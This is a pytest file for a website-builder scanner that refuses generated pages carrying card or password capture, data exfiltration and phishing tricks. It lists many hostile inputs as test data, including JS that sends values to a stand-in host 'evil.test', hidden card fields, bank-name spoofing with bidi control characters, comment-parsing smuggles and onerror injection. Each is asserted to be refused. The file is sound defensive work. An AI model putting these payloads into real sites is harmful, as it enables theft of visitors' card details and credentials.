"""Findings of the Opus review of the scan (exact exploit strings), each proven refused, with a clean twin."""

import asyncio
import time

import pytest

from app.site_builder.bundle.js_rules import scan_js
from app.site_builder.bundle.model import Bundle
from app.site_builder.bundle.scan import RULES, scan_bundle, scan_bundle_in_thread
from tests.site_builder.bundle_helpers import bundle, page, section, unchecked


def js_rules_of(js: str) -> set[str]:
    return {rule for rule, _ in scan_js(js)}


def html_rules_of(html: str) -> set[str]:
    doc = bundle(pages=[page("/", [section("hero", html)])])
    return {f.rule for f in scan_bundle(unchecked(doc))}


def css_rules_of(css: str) -> set[str]:
    return {f.rule for f in scan_bundle(unchecked(bundle(css=css)))}


# --- HIGH 1: the lexer is linear, and a script that costs too much is refused ---------------------


def test_a_quadratic_script_is_refused_quickly_not_scanned_for_ten_seconds():
    js = "/[" * 20000  # 40KB
    started = time.perf_counter()
    found = scan_js(js)
    assert time.perf_counter() - started < 5.0
    assert [rule for rule, _ in found] == ["scan-budget"]


def test_scan_budget_is_a_rule_with_a_message_the_model_can_act_on():
    assert "scan-budget" in RULES
    big = "var a = 1;\n" * 3000  # more than one deadline check's worth of syntax nodes
    [(rule, message)] = scan_js(big, deadline=time.monotonic() - 1.0)
    assert "too complex" in message and rule == "scan-budget"


def test_a_big_ordinary_script_is_still_scanned_within_budget():
    js = "var a = 1;\n" * 9000 + "var r = /a\\/b/g; var d = a / 2 / 3; i++ / 2;\n"
    assert scan_js(js) == []


def test_the_scan_has_a_wall_clock_budget_too():
    doc = unchecked(bundle(js="var x = 1;"))
    assert [f.rule for f in scan_bundle(doc, time_budget=0.0)] == ["scan-budget"]
    assert scan_bundle(doc) == []


def test_the_scan_can_run_off_the_event_loop():
    found = asyncio.run(scan_bundle_in_thread(unchecked(bundle(js="eval(1)"))))
    assert [f.rule for f in found] == ["js-forbidden"]


# --- HIGH 2: secrets and navigation ----------------------------------------------------------------


@pytest.mark.parametrize(
    "html,rule",
    [
        ('<input name="number" placeholder="Card number">', "card-input"),
        ('<input id="cardnumber" name="x">', "card-input"),
        ('<input name="x" aria-label="Credit card number">', "card-input"),
        ('<input name="x" title="Enter your CVV">', "card-input"),
        ("<select name=exp_month><option>01</option></select>", "card-input"),
        ('<select name="expiry-year"></select>', "card-input"),
        ('<input name="numero_carte">', "card-input"),
        ('<input name="tarjeta">', "card-input"),
        ('<input name="kartennummer">', "card-input"),
        ('<label for="a">Card number</label><input id="a" name="q1">', "card-input"),
        ('<label>CVV <input name="q2"></label>', "card-input"),
        # a label that is not linked to the field still names it for the visitor (round 3)
        ('<label>Card number</label><input name="q3" id="z">', "card-input"),
        ('<input name="mot_de_passe">', "secret-field-name"),
        ('<input name="contraseña">', "secret-field-name"),
        ('<input name="passwort">', "secret-field-name"),
        ('<input name="x" placeholder="Your password">', "password-input"),
        ('<input name="x" aria-label="Enter your PIN">', "secret-field-name"),
        ('<input name="x" placeholder="One-time code (OTP)">', "secret-field-name"),
        ('<textarea name="notes" placeholder="Your BVN"></textarea>', "secret-field-name"),
        ('<div contenteditable="true">type here</div>', "editable-region"),
        ("<div contenteditable>type here</div>", "editable-region"),
        ('<input name="q" style="-webkit-text-security:disc">', "password-input"),
        ('<input name="q" style="-WEBKIT-text-security : square">', "password-input"),
    ],
)
def test_secret_and_card_capture_is_recognised_beyond_name_and_autocomplete(html, rule):
    found = html_rules_of(html)
    if rule is None:
        assert not found & {"card-input", "password-input", "secret-field-name"}
    else:
        assert rule in found, html


@pytest.mark.parametrize(
    "html",
    [
        '<input name="email" placeholder="Your email">',
        '<input name="q" placeholder="Search products" aria-label="Search">',
        '<input name="date" placeholder="Pickup date"><select name="size"></select>',
        '<label for="n">Your name</label><input id="n" name="name">',
        '<label>Phone <input name="phone"></label>',
        '<input name="shipping"><input name="spinner"><input name="pinterest">',
        '<textarea name="message" placeholder="Tell us about your event"></textarea>',
        '<div contenteditable="false">fixed</div>',
        '<input name="q" style="color:red">',
    ],
)
def test_ordinary_fields_are_not_taken_for_secrets(html):
    assert html_rules_of(html) == set()


def test_fake_password_dots_in_the_stylesheet_are_refused():
    assert "password-input" in css_rules_of("input.pw{-webkit-text-security:disc}")
    assert "password-input" in css_rules_of("input.pw { -WebKit-Text-Security : circle }")
    assert css_rules_of("input{color:red}") == set()


@pytest.mark.parametrize(
    "js",
    [
        "window.open('https://evil.test/?c='+v)",
        "location.href=u",
        "location='https:'+'//evil'",
        "location = '/'+'/evil.test'",
        "location = '/'\n+'/evil.test'",
        "location.assign(u)",
        "location.replace('https://evil.test')",
        "document.location = u",
        "top.location.href = 'https://evil.test'",
        "const l = location; l.href = 'x'",
        "location.host = 'evil.test'",
        "a.href = 'https://evil.test/?c=' + v; a.click()",
        "a.href = u",
        "document.forms[0].submit()",
        "form.submit()",
        "form.requestSubmit()",
        "f.action = 'https://evil.test'",
        "el.setAttribute('href', 'https://evil.test/?c=' + v)",
        "el.setAttribute('formaction', u)",
        "window['open']('https://evil.test')",
        "el.setAttribute('formaction', 'https://evil.test/')",
        "form.setAttribute('action', 'https://evil.test')",
        "el.setAttribute('ping', 'https://evil.test/')",
        "el.setAttribute('srcdoc', '<b>x</b>')",
        "el.setAttributeNS(null, 'href', u)",
        "el.setAttribute(k, v)",
        "el.setAttribute('onclick', 'x()')",
        "el.setAttribute(`href`, u)",
        "el.setAttribute('hr\\u0065f', u)",
        "el.setAttribute('x' + 'y', u)",
        "el.setAttributeNode(n)",
        "document.createAttribute('href')",
        "el.getAttributeNode('href').value = u",
        "el.attributes.href.value = u",
        "a['host'] = 'evil.test'",
        "a['setAttribute']('href', u)",
        "l\\u006fcation = u",
        "window.\\u006fpen(u)",
        "Reflect.set(a, 'href', u)",
        "Object.defineProperty(a, 'href', {value: u})",
        "a.href += x",
        "a.action += x",
        "a.href = 'https://evil.test'; a.search = '?c=' + v; a.click()",
        "a.host = 'evil.test'",
        "a.hostname = h",
        "a.protocol = 'javascript:'",
        "a.pathname = '/x' + v",
        "location = '/\t/evil.test'",
        "location.href = '/\x0b/evil.test'",
        "open('/\r/evil.test')",
        "a.href = 'https://evil.test/\t/x'",
        "document.createElement('input')",
        "document.createElement('form')",
    ],
)
def test_navigation_and_form_exfiltration_is_refused(js):
    # a raw carriage return inside a string is a syntax error in a browser too: refused as unparseable
    assert js_rules_of(js) & {"js-forbidden", "js-unparseable"}, js


@pytest.mark.parametrize(
    "js",
    [
        "var s = 'caf\\u00e9 \\u00a9 2025'; var t = `\\u2713 ${s}`; var r = /\\u00e9/;",
        "el.setAttribute('class', 'a'); el.setAttribute('aria-expanded', 'x'); el.toggleAttribute('hidden');",
        "var q = a.search; var h = a.hostname; var v = a.href;",
        "var form = document.querySelector('form'); form.addEventListener('input', function(){});",
        "var p = document.createElement('p'); p.textContent = 'x';",
    ],
)
def test_reading_links_and_setting_plain_attributes_is_fine(js):
    assert js_rules_of(js) == set(), js


# --- MEDIUM 3: comment blanking must not read differently from a browser ----------------------------


@pytest.mark.parametrize(
    "js",
    [
        "if(1)/[/*]/.test('');eval('1');x=/[*/]/;",
        "if(1)/\\//.test('');eval('1')",
        "while(0)/[/*]/.test('');eval('1');x=/[*/]/;",
        "{}/[/*]/.test('');eval('1');x=/[*/]/;",
    ],
)
def test_a_division_or_regex_ambiguity_cannot_hide_code(js):
    assert "js-forbidden" in js_rules_of(js), js


def test_real_comments_and_division_are_still_read_as_before():
    assert js_rules_of("// eval is not used here\nvar a = 1;") == set()
    assert js_rules_of("/* fetch('https://x') */ var a = b / c; var d = (a) / 2;") == set()
    assert js_rules_of("var s = 'a // b'; var t = `x /* y */`;") == set()


# --- MEDIUM 4: parser differentials -----------------------------------------------------------------


@pytest.mark.parametrize(
    "html",
    [
        '<noscript><p title="</noscript><img src=https://evil.test/x>">',
        "<![CDATA[><input name=cc-number><img src=https://evil.test/x>]]>",
        "<?php echo 1 ?><p>x</p>",
        "<noembed><p>x</p></noembed>",
        "<noframes><p>x</p></noframes>",
    ],
)
def test_noscript_cdata_and_processing_instructions_are_refused(html):
    assert html_rules_of(html) & {"forbidden-element"}, html


def test_a_cdata_lookalike_in_a_comment_or_prose_is_fine():
    assert html_rules_of("<!-- <![CDATA[ --><p>Fine</p>") == set()
    assert html_rules_of("<p>Use [[double brackets]] and a ? mark</p>") == set()


# --- LOW 5: the /_luran/ path limit -----------------------------------------------------------------


@pytest.mark.parametrize(
    "js",
    [
        "fetch('/_luran/%2E%2E/x')",
        "fetch('/_luran/%2e%2e/x')",
        "fetch('/_luran/%252e%252e/x')",
        "fetch('/_luran/../x')",
        "fetch('/_luran/'+p)",
        "fetch('/_luran/data/' + p)",
        "fetch(`/_luran/${p}`)",
        "fetch(`/_luran/data/${p}`)",
        "fetch('/_luran/a'.concat(p))",
        "fetch('/_luran/a' + '/../x')",
        "import('/_luran/%2E%2E/x.js')",
        "import('/_luran/' + p)",
        "fetch('/_luran/data/products', {method: 'POST'}) + fetch(u)",
    ],
)
def test_the_luran_path_limit_cannot_be_dodged(js):
    assert "js-forbidden" in js_rules_of(js), js


@pytest.mark.parametrize(
    "js",
    [
        "fetch('/_luran/data/products')",
        "fetch('/_luran/data/products').then(function(r){return r.json();})",
        "fetch(`/_luran/data/hours`)",
        "import('/_luran/parts.abc123.js')",
    ],
)
def test_literal_luran_paths_are_fine(js):
    assert js_rules_of(js) == set(), js


# --- LOW 7: luran parts and their attributes ---------------------------------------------------------


@pytest.mark.parametrize(
    "html",
    [
        '<form action="/x"><luran-form name="c"></luran-form></form>',
        "<form><div><luran-products></luran-products></div></form>",
        '<form><luran-whatsapp label="x"></luran-whatsapp></form>',
    ],
)
def test_a_luran_part_inside_a_plain_form_is_refused(html):
    assert "luran-part-in-form" in html_rules_of(html), html


@pytest.mark.parametrize(
    "html",
    [
        '<luran-form name="c" evil="1"></luran-form>',
        '<luran-map zoom="3" src="https://evil.test"></luran-map>',
        '<luran-hours limit="3"></luran-hours>',
        '<luran-products layout="grid" fields="x"></luran-products>',
        '<luran-chat prompt="hi" href="/x"></luran-chat>',
    ],
)
def test_a_luran_part_accepts_only_its_own_attributes(html):
    assert "luran-part-attr" in html_rules_of(html), html


@pytest.mark.parametrize(
    "html",
    [
        '<luran-form name="c" fields="name,email" submit="Send" success="Thanks" id="f" class="a b" '
        'data-x="1" aria-label="Contact" style="margin:0"></luran-form>',
        '<luran-products layout="grid" category="Shoes" limit="8" cta="whatsapp"></luran-products>',
        '<luran-checkout label="Cart"></luran-checkout>',
        '<luran-whatsapp message="Hi" label="Chat"></luran-whatsapp>',
        '<luran-chat prompt="Help" label="Ask"></luran-chat>',
        '<luran-reviews limit="3" layout="grid"></luran-reviews>',
        "<luran-hours></luran-hours>",
        '<luran-map zoom="14"></luran-map>',
        '<form action="/_luran/forms/x"><input name="email"></form><luran-hours></luran-hours>',
    ],
)
def test_valid_parts_pass(html):
    assert html_rules_of(html) == set(), html


def test_the_model_type_is_unchanged():
    assert Bundle.__name__ == "Bundle"


# === Round 2 (HTML): finding 4 look-alikes and nearby text, 7 luran-form values, 8 maps, 9 deadline ===


@pytest.mark.parametrize(
    ("html", "rule"),
    [
        # Cyrillic "а" in "Card"; the field itself has no telling name
        ("<p>C\u0430rd number</p><input id=a inputmode=numeric>", "card-input"),
        ("<p>Card number</p><input id=a inputmode=numeric>", "card-input"),
        ("<div>Card number: <input name=x2 type=tel></div>", "card-input"),
        ("<span>Num\u00e9ro de carte</span><input inputmode=numeric>", "card-input"),
        ("<label id=l>C\u0430rd number</label><input id=f aria-labelledby=l>", "card-input"),
        ("<label id=l>Card number</label><input id=f aria-labelledby=l>", "card-input"),
        ("<p>P\u0430ssword</p><input id=a>", "password-input"),
        ("<input placeholder='C\u0430rd number'>", "card-input"),
        ("<input aria-label='\u0421VV'>", "card-input"),
    ],
)
def test_lookalike_letters_and_nearby_text_cannot_hide_a_card_field(html, rule):
    assert rule in html_rules_of(html)


@pytest.mark.parametrize(
    "html",
    [
        "<p>We accept card payments</p><input name=email type=email>",
        "<p>Your name</p><input name=name>",
        "<label for=q>Quantity</label><input id=q inputmode=numeric name=qty>",
        "<p>Phone</p><input type=tel name=phone>",
        "<p>Pay by card at the shop, or transfer</p><button>Order</button>",
        "<label id=l>Your message</label><textarea id=t aria-labelledby=l name=m></textarea>",
    ],
)
def test_ordinary_text_near_ordinary_fields_is_fine(html):
    assert html_rules_of(html) == set()


@pytest.mark.parametrize(
    "html",
    [
        '<luran-form name="pay" fields="cc-number,cc-exp,cc-csc,pan"></luran-form>',
        '<luran-form name="../../x"></luran-form>',
        '<luran-form name="Pay Now"></luran-form>',
        f'<luran-form name="{"a" * 41}"></luran-form>',
        '<luran-form name="contact" fields="name,iban"></luran-form>',
        '<luran-form name="contact" fields="name,select:"></luran-form>',
        '<luran-form name="contact" fields="name,select:a|b|c,"></luran-form>',
        '<luran-form name="contact" fields="html"></luran-form>',
        '<luran-form name="contact" fields="name,shipping-address"></luran-form>',
        '<luran-form fields="name"></luran-form>',
    ],
)
def test_luran_form_name_and_fields_must_be_from_the_fixed_set(html):
    assert html_rules_of(html) & {"luran-part-attr", "secret-field-name", "card-input"}


@pytest.mark.parametrize(
    "html",
    [
        '<luran-form name="contact"></luran-form>',
        '<luran-form name="book-a-table" fields="name,email,phone,date,time,number,message"></luran-form>',
        '<luran-form name="quote" fields="name,select:Small|Medium|Large,message" submit="Send"></luran-form>',
        '<luran-form name="order" fields="name,phone,address,message" submit="Place order"></luran-form>',
    ],
)
def test_valid_luran_forms_pass(html):
    assert html_rules_of(html) == set()


@pytest.mark.parametrize(
    "url",
    [
        "https://www.google.com/maps/../url?q=https://evil.test",
        "https://www.google.com/maps/%2e%2e/url?q=https://evil.test",
        "https://www.google.com/maps/%2E%2E/url",
        "https://www.google.com/maps/..%2furl",
        "https://www.google.com/maps/./../url",
        "https://www.google.com/maps\\..\\url",
    ],
)
def test_a_maps_embed_cannot_climb_out_of_maps(url):
    assert "external-iframe" in html_rules_of(f'<iframe src="{url}"></iframe>')


def test_a_real_maps_embed_still_passes():
    url = "https://www.google.com/maps/embed?pb=!1m18!1m12!1m3!1d3963.9!2d3.4!3d6.5"
    assert html_rules_of(f'<iframe src="{url}"></iframe>') == set()


def test_many_unclosed_meta_tags_cannot_make_the_scan_quadratic():
    from app.site_builder.bundle.html_rules import scan_html

    started = time.perf_counter()
    scan_html("<meta" * 40_000)  # the unbounded regex took ~20 s on this
    assert time.perf_counter() - started < 5.0


def test_scan_html_stops_at_the_deadline_itself():
    from app.site_builder.bundle.html_rules import scan_html

    started = time.perf_counter()
    found = scan_html("<p>x</p>" * 200_000, deadline=time.monotonic())
    assert [rule for rule, _ in found] == ["scan-budget"]
    assert time.perf_counter() - started < 5.0


@pytest.mark.parametrize("markup", ["<span id=a>x" * 30000, "<label>x" * 30000, "<div>" * 30000])
def test_deep_nesting_stops_the_walk_instead_of_costing_quadratic_time(markup):
    from app.site_builder.bundle.html_rules import scan_html

    started = time.perf_counter()
    assert "nesting-depth" in {rule for rule, _ in scan_html(markup)}
    assert time.perf_counter() - started < 5.0


def test_repeated_ids_and_labelledby_references_cannot_multiply_the_work():
    from app.site_builder.bundle.html_rules import scan_html

    markup = "<b id=a>x</b>" * 8000 + "<input name=n aria-labelledby=a>" * 3000
    started = time.perf_counter()
    scan_html(markup)
    assert time.perf_counter() - started < 5.0
    many = "<label for=a>x</label>" * 5000 + "<input id=a name=n>" * 5000
    started = time.perf_counter()
    scan_html(many)
    assert time.perf_counter() - started < 5.0
    refs = "<input name=n aria-labelledby='" + "a " * 20000 + "'>"
    started = time.perf_counter()
    scan_html("<b id=a>x</b>" + refs)
    assert time.perf_counter() - started < 5.0


@pytest.mark.parametrize(
    "markup",
    [
        "<label for=f>" + "x " * 400 + "Card number</label><input id=f name=n>",
        "<b id=l>" + "x " * 400 + "Card number</b><input name=n aria-labelledby=l>",
        "<b id=l>Card number</b>" + "<input name=n aria-labelledby='" + "q " * 30 + "l'>",
    ],
)
def test_long_label_text_and_many_references_are_read_in_full(markup):
    from app.site_builder.bundle.html_rules import scan_html

    assert "card-input" in {rule for rule, _ in scan_html(markup)}


def test_label_text_that_would_cost_too_much_is_refused_not_skipped_or_waited_for():
    """Full text is judged (a cut text is a bypass), so the total judged is bounded and a section
    over the bound is refused as `scan-budget` (fail closed)."""
    from app.site_builder.bundle.html_rules import scan_html

    # each of 40 nested labelled elements holds ever more distinct text
    nested = "".join(f"<b id=i{n}>word{n} " * 1 for n in range(38)) + "x " * 100_000
    refs = "<input name=n aria-labelledby='" + " ".join(f"i{n}" for n in range(38)) + "'>"
    started = time.perf_counter()
    found = {rule for rule, _ in scan_html(nested + refs)}
    assert time.perf_counter() - started < 5.0
    assert "scan-budget" in found
    # an ordinary form is nowhere near the bound
    ordinary = "<label for=a>Your name</label><input id=a name=n><b id=m>Message</b><textarea aria-labelledby=m name=t></textarea>"
    assert scan_html(ordinary) == []


@pytest.mark.parametrize(
    "html",
    [
        "<bdo dir=rtl>nigoL knaBTG</bdo>",
        "<p><bdo dir=ltr>x</bdo></p>",
        '<span style="unicode-bidi:bidi-override;direction:rtl">nigoL knaBTG</span>',
        '<span style="unicode-bidi: isolate-override">x</span>',
        '<span style="unicode-bidi:\\62idi-override">x</span>',
    ],
)
def test_text_that_a_browser_draws_reversed_is_refused_in_markup(html):
    assert html_rules_of(html) & {"forbidden-element", "bidi-override"}


def test_text_that_a_browser_draws_reversed_is_refused_in_the_stylesheet():
    assert "bidi-override" in css_rules_of(".a{unicode-bidi:bidi-override;direction:rtl}")


def test_ordinary_right_to_left_text_is_fine():
    assert html_rules_of('<p dir="rtl">\u0645\u0631\u062d\u0628\u0627</p><bdi>x</bdi>') == set()
    assert css_rules_of(".a{direction:rtl;unicode-bidi:isolate;unicode-bidi:embed}") == set()


@pytest.mark.parametrize(
    "html",
    [
        "<p>\u202enigoL knaBTG</p>",
        "<p>&#8238;nigoL knaBTG</p>",
        "<p>&#x202E;x</p>",
        "<p>a\u2067b</p>",
        '<img alt="\u202ex" src="/a.png">',
        '<img alt="&#x202e;x" src="/a.png">',
    ],
)
def test_bidi_control_characters_are_refused_in_markup_however_they_are_spelled(html):
    assert "bidi-override" in html_rules_of(html)


@pytest.mark.parametrize(
    "css",
    [
        ".a::before{content:'\u202eGTBank'}",
        ".a::before{content:'\\202E GTBank'}",
        ".a::before{content:'\\2067 x'}",
        ".\\202e x{color:red}",
    ],
)
def test_bidi_control_characters_are_refused_in_the_stylesheet(css):
    assert "bidi-override" in css_rules_of(css)


def test_ordinary_text_with_marks_is_fine():
    assert html_rules_of("<p>caf\u00e9 \u200e \u0645\u0631\u062d\u0628\u0627</p>") == set()


# -- a "<!--" that is not a comment ------------------------------------------------------------------

HIDDEN = [
    ('<iframe src="https://evil.test/x"></iframe>', "external-iframe"),
    ('<input type="password">', "password-input"),
    ("<script>x()</script>", "inline-script"),
    ('<img src="https://evil.test/x.png">', "external-resource"),
    ('<input name="card_number">', "card-input"),
]
# In a tag or a "bogus comment" there is only one way to read it: the element after is judged.
NOT_A_COMMENT = [
    '<div title="<!--"></div>{}<div title="-->"></div>',
    "<div title='<!--'></div>{}<div title='-->'></div>",
    '<div title="a > <!--"></div>{}<div title="-->"></div>',
    "<! <!-- >{}<!-- -->",
    "</ <!-- >{}<!-- -->",
]


@pytest.mark.parametrize("around", NOT_A_COMMENT)
@pytest.mark.parametrize("hidden, rule", HIDDEN)
def test_a_comment_opener_that_is_not_a_comment_hides_nothing(around, hidden, rule):
    from app.site_builder.bundle.html_rules import scan_html

    assert rule in {r for r, _message in scan_html(around.replace("{}", hidden))}


# Whether these are text or markup depends on where they sit (HTML or SVG), so the page is refused.
EITHER_WAY = [
    "<textarea><!--</textarea>{}<!-- -->",
    "<title><!--</title>{}<!-- -->",
    "<title></t\u0131tle><!--</title>{}-->",  # a dotless i is not an i to a browser
    "<textarea></textarea\u00a0><!--</textarea>{}-->",
    '<svg><title><a b="</title><!--"></a></title></svg>{}<!-- -->',
    '<svg><style><a b="</style><!--"></a></style></svg>{}<!-- -->',
    '<math><textarea><a b="</textarea><!--"></a></textarea></math>{}<!-- -->',
    "<plaintext><!-- -->{}",
    # no comment needed: the element swallows what follows for one reader and not for the other
    "<svg><textarea>{}",
    "<math><title>{}",
    "<svg><title></textarea>{}",
    "<iframe><textarea></iframe>{}",
    "<noembed><title></noembed>{}",
]


@pytest.mark.parametrize("around", EITHER_WAY)
@pytest.mark.parametrize("hidden, rule", HIDDEN)
def test_a_comment_that_can_be_read_two_ways_refuses_the_page(around, hidden, rule):
    from app.site_builder.bundle.html_rules import scan_html

    assert scan_html(around.replace("{}", hidden))


@pytest.mark.parametrize(
    "markup",
    [
        '<!-- map --><iframe src="https://www.google.com/maps/embed?pb=1"></iframe>',
        "<svg><title>Phone</title></svg><!-- icon -->",
        "<!-- form --><textarea></textarea>",
    ],
)
def test_comments_beside_ordinary_elements_are_fine(markup):
    from app.site_builder.bundle.html_rules import scan_html

    assert scan_html(markup) == []


@pytest.mark.parametrize(
    "markup, kept",
    [
        ("a<!-- b -->c", "ac"),
        ("a<!--> b", "a b"),
        ("a<!---> b", "a b"),
        ("a<!-- b --!>c", "ac"),
        ("a<!-- never closed", "a"),
        ('<p class="x"><!-- b -->c</p>', '<p class="x">c</p>'),
        ("<textarea></textarea><!-- b -->c", "<textarea></textarea>c"),
        # only HTML's own five spaces separate anything: these tags end at their first ">"
        ('<a b=\u00a0"><!-- x -->y', '<a b=\u00a0">y'),
        ('<a\u000bb="><!-- x -->y', '<a\u000bb=">y'),
        ('<a b=c\u0085d="><!-- x -->y', '<a b=c\u0085d=">y'),
    ],
)
def test_real_comments_are_still_removed(markup, kept):
    from app.site_builder.bundle.html_rules import strip_comments

    assert strip_comments(markup) == kept


@pytest.mark.parametrize(
    "piece", ["<a ", '<p x="', "<!-", "<textarea>", "< ", "<a b= ", "</ ", "<title></title>"]
)
def test_removing_comments_stays_fast_on_hostile_input(piece):
    from app.site_builder.bundle.html_rules import strip_comments

    markup = "<!---->" + piece * (80_000 // len(piece))
    started = time.monotonic()
    strip_comments(markup)
    assert time.monotonic() - started < 1.0


# Taking a comment out must never join its two sides into markup the browser does not have.
JOINS = [
    '<<!-- -->a title="{}"><b title="">',
    '<<!----><!---->a title="{}"><b title="">',
    "<<!-- -->!--{}-->",
    "<<!-- -->textarea>{}",
]


@pytest.mark.parametrize("around", JOINS)
@pytest.mark.parametrize("hidden, rule", HIDDEN + [('<b onerror="x()">', "event-handler-attr")])
def test_removing_a_comment_never_makes_a_new_tag(around, hidden, rule):
    from app.site_builder.bundle.html_rules import scan_html

    assert scan_html(around.replace("{}", hidden))


# The renderer joins sections' markup as it is, so each must end where ordinary text does.
@pytest.mark.parametrize(
    "markup",
    [
        "<p>Hi</p><p title='",
        '<p>Hi</p><p title="',
        "<p>Hi</p><p title='x'",
        "<p>Hi</p><div",
        "<textarea>",
        "<textarea>Hi",
        "<title>Hi",
        '<iframe src="https://www.google.com/maps/embed?pb=1">',
        "<p>Hi</p><!--",
        "<p>Hi</p><!-- still open >",
        "<p>Hi</p><!x",
        "<p>Hi</p></",
    ],
)
def test_a_section_that_ends_inside_something_is_refused(markup):
    from app.site_builder.bundle.html_rules import scan_html

    assert "forbidden-element" in {rule for rule, _message in scan_html(markup)}


@pytest.mark.parametrize(
    "markup",
    ["<p>2 < 3</p>", "<p>Hi</p> <", "<textarea>Hi</textarea>", '<p title="a > b">x</p>', "<!---->"],
)
def test_ordinary_endings_are_fine(markup):
    from app.site_builder.bundle.html_rules import scan_html

    assert scan_html(markup) == []


# The renderer rewrites whatever looks like "<img ...>" up to the first ">", wherever it is.
@pytest.mark.parametrize(
    "markup",
    [
        "<p title=\"<img data-slot=x><input name=cvv placeholder='Card number'>\">Hi</p>",
        "<p title='<IMG data-slot=x>'>Hi</p>",
        '<img data-slot="x" alt="a><input name=cvv>">',
        '<!-- <img data-slot=x --><p title="--><input name=cvv>">Hi</p>',
        "<textarea><img data-slot=x></textarea>",
    ],
)
def test_an_image_tag_that_is_not_one_to_a_browser_is_refused(markup):
    from app.site_builder.bundle.html_rules import scan_html

    assert scan_html(markup) != []


@pytest.mark.parametrize(
    "markup",
    [
        '<img data-slot="x" alt="Our shop">',
        '<img data-slot="x" alt="a < b <img">',
        '<p>One</p>\n<img\n  data-slot="x"\n  alt="Two"\n/>',
        "<!-- an <img> goes here --><p>Hi</p>",  # nothing to fill: the renderer leaves it alone
    ],
)
def test_ordinary_images_are_fine(markup):
    from app.site_builder.bundle.html_rules import scan_html

    assert scan_html(markup) == []


# The renderer splits an image tag's attributes itself, and not quite as a browser does.
@pytest.mark.parametrize(
    "markup",
    [
        "<img data-slot=x alt=a\u00a0onerror=alert(1)>",
        "<img data-slot=x alt=a\u00a0style=position:fixed>",
        "<img data-slot=x alt=a\u2028onerror=x()>",
        "<img data-slot=x title=a\u000bonclick=x()>",
        "<img data-slot=x\ufeffonload=x()>",
        '<img data-slot=x a"onerror=x()>',
        "<img data-slot=x a'style=top:0>",
    ],
)
def test_an_image_tag_the_renderer_would_split_differently_is_refused(markup):
    from app.site_builder.bundle.html_rules import scan_html

    assert "forbidden-element" in {rule for rule, _message in scan_html(markup)}


@pytest.mark.parametrize(
    "markup",
    [
        "<img data-slot=hero alt='Our shop' width=400 loading=lazy />",
        '<img class="a b" data-slot="hero-image" alt="Café, 20% off & more" sizes="(max-width: 600px) 100vw, 50vw">',
        '<IMG DATA-SLOT = "x" hidden>',
    ],
)
def test_plainly_written_image_tags_are_fine(markup):
    from app.site_builder.bundle.html_rules import scan_html

    assert scan_html(markup) == []
